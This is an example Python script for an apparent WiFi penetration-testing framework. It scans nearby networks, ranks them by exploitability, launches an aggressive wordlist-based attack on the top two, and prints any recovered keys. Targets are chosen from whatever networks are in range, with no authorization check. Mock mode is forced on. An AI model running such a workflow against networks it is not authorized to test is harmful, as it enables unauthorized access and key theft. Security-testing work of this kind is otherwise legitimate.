"""
Red WiFi Example: Automated Attack Workflow
===========================================
Demonstrates end-to-end target discovery, exploitability ranking, and assessment.
"""

import os
import sys

# Ensure parent directory is on sys.path for direct execution
sys.path.insert(0, os.path.abspath(os.path.join(os.path.dirname(__file__), "..")))

from red_wifi import (
    AttackMode,
    AttackStrategy,
    AutomatedAttacker,
    WiFiPentestFramework,
)


def main() -> None:
    """Run automated WiFi assessment."""
    use_mock = "--mock" in sys.argv or "--demo" in sys.argv or True  # Safe default for example execution
    print("Initializing Red WiFi Framework...")
    framework = WiFiPentestFramework("wlan0", mock=use_mock)

    if not framework.initialize():
        print("Failed to initialize framework.")
        return

    # Survey spectrum
    print("\nScanning for networks...")
    networks = framework.scan_networks(duration=2 if use_mock else 15)

    if not networks:
        print("No networks discovered.")
        return

    # Setup attacker
    print(f"\nDiscovered {len(networks)} network(s)")
    attacker = AutomatedAttacker(framework)

    # Rank targets by exploitability
    ranked_targets = attacker.rank_targets(networks)

    print("\nTop Candidate Targets:")
    for i, (target, score) in enumerate(ranked_targets[:5], 1):
        print(f"  {i}. {target.ssid:<25} ({target.bssid}) - Exploitability Score: {score:.1f}")

    # Select top targets
    targets = [net for net, _ in ranked_targets[:2]]

    # Execute attacks
    print("\nLaunching assessment pipeline...")
    results = attacker.multi_target_attack(
        targets,
        mode=AttackMode.AGGRESSIVE,
        strategy=AttackStrategy.HYBRID,
        wordlist="rockyou.txt",
    )

    # Display results
    print("\n" + "=" * 60)
    print("ASSESSMENT RESULTS")
    print("=" * 60)

    for result in results:
        status = "COMPROMISED / VALIDATED" if result.success else "RESISTANT"
        print(f"\nTarget: {result.target.ssid} ({result.target.bssid})")
        print(f"Status: {status}")
        print(f"Method: {result.method}")
        if result.password:
            print(f"Key / Secret: {result.password}")
        print(f"Duration: {result.duration:.2f}s")

    # Get telemetry statistics
    stats = attacker.get_statistics()
    print("\n" + "=" * 60)
    print("EXECUTION TELEMETRY")
    print("=" * 60)
    print(f"Total Attacks: {stats.get('total_attacks', 0)}")
    print(f"Successful: {stats.get('successful', 0)}")
    print(f"Success Rate: {stats.get('success_rate', 0):.1f}%")
    print(f"Total Duration: {stats.get('total_duration', 0):.1f}s")
    print(f"Average Duration: {stats.get('average_duration', 0):.1f}s")

    # Save session
    print("\nSaving session state...")
    framework.session_data["attack_results"] = [r.to_dict() for r in results]
    framework.save_session("automated_attack_session.json")
    framework.generate_report("html")

    print("Assessment complete! Report generated: pentest_report.html")


if __name__ == "__main__":
    main()
